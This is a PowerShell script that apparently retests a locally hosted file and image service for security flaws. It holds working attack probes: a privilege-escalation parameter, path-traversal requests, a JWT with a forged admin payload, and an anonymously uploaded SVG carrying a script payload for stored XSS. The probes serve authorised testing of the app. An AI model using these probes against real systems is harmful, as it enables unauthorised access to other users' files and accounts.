$ErrorActionPreference = "Continue"
$base = "http://127.0.0.1:8080"
function Post($url, $obj) {
  try { $r = Invoke-WebRequest -Uri $url -Method Post -ContentType "application/json" -Body ([System.Text.Encoding]::UTF8.GetBytes(($obj | ConvertTo-Json -Compress))) -UseBasicParsing; return @{code=[int]$r.StatusCode; body=$r.Content} }
  catch { $resp=$_.Exception.Response; if($resp){ $sr=New-Object System.IO.StreamReader($resp.GetResponseStream()); return @{code=[int]$resp.StatusCode; body=$sr.ReadToEnd()} }; return @{code=-1; body=$_.Exception.Message} }
}
function Get1($url, $headers) {
  try { $p=@{Uri=$url;UseBasicParsing=$true}; if($headers){$p.Headers=$headers}; $r=Invoke-WebRequest @p; return @{code=[int]$r.StatusCode; body=$r.Content; raw=$r} }
  catch { $resp=$_.Exception.Response; if($resp){ $sr=New-Object System.IO.StreamReader($resp.GetResponseStream()); return @{code=[int]$resp.StatusCode; body=$sr.ReadToEnd(); raw=$null} }; return @{code=-1; body=$_.Exception.Message; raw=$null} }
}

# --- 复用上一轮注册的账号做越权复测（若已被清理则重建） ---
$l = Post "$base/api/auth/login" @{ username = "seca97998"; password = "pass123456" }
$tok1 = ($l.body | ConvertFrom-Json).token
if (-not $tok1) { $nb = "seca" + (Get-Random -Maximum 9999); $l = Post "$base/api/auth/register" @{ username = $nb; password = "pass123456" }; $tok1 = ($l.body | ConvertFrom-Json).token; $u1 = $nb } else { $u1 = "seca97998" }
$h1 = @{ Authorization = "Bearer $tok1" }

Write-Output "--- 越权复测 (u1=$u1) ---"
$r = Get1 "$base/api/files?path=" $h1;                       Write-Output ("A1  own root                    " + $r.code)
$r = Get1 "$base/api/files?path=&asUser=secb97998" $h1;      Write-Output ("A2  asUser=secb                 " + $r.code + " " + (($r.body -replace "\s+"," ").Substring(0,[Math]::Min(90,($r.body -replace "\s+"," ").Length))))
$r = Get1 "$base/api/files?path=..%2Fsecb97998" $h1;         Write-Output ("A3  path=../secb                " + $r.code + " " + (($r.body -replace "\s+"," ").Substring(0,[Math]::Min(90,($r.body -replace "\s+"," ").Length))))
$r = Get1 "$base/api/files?path=..%2F..%2F..%2F" $h1;        Write-Output ("A4  path=../../../              " + $r.code + " " + (($r.body -replace "\s+"," ").Substring(0,[Math]::Min(90,($r.body -replace "\s+"," ").Length))))

Write-Output "--- JWT 篡改 ---"
$parts = $tok1.Split(".")
$fake = $parts[0] + "." + [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('{"uid":1,"u":"admin","exp":9999999999}')).TrimEnd("=").Replace("+","-").Replace("/","_") + "." + $parts[2]
$r = Get1 "$base/api/auth/me" @{ Authorization = "Bearer $fake" }; Write-Output ("J1  tampered uid=1 token        " + $r.code + " " + $r.body)

Write-Output "--- 未授权图片接口 ---"
$r = Get1 "$base/api/list" $null;  Write-Output ("U1  /api/list                   " + $r.code + " " + (($r.body -replace "\s+"," ").Substring(0,[Math]::Min(120,($r.body -replace "\s+"," ").Length))))

Write-Output "--- SVG 存储型 XSS 链 ---"
$svgPath = Join-Path (Get-Location) "_xss_probe.svg"
$svg = '<svg xmlns="http://www.w3.org/2000/svg" width="200" height="80"><script>alert(document.domain)</script><text x="10" y="45" font-size="16">probe</text></svg>'
[IO.File]::WriteAllText($svgPath, $svg, (New-Object Text.UTF8Encoding($false)))
$up = & curl.exe -s -F ("file=@" + $svgPath + ";type=image/svg+xml") "$base/api/upload"
Write-Output ("S1  anonymous svg upload       " + $up)
$v = Get1 "$base/view/_xss_probe.svg?t=wpan" $null
Write-Output ("S2  GET /view svg              " + $v.code)
if ($v.raw) {
  Write-Output ("S3  Content-Type               " + $v.raw.Headers["Content-Type"])
  Write-Output ("S4  Content-Disposition        " + $v.raw.Headers["Content-Disposition"])
  Write-Output ("S5  X-Content-Type-Options     " + $v.raw.Headers["X-Content-Type-Options"])
  Write-Output ("S6  CSP                        " + $v.raw.Headers["Content-Security-Policy"])
}
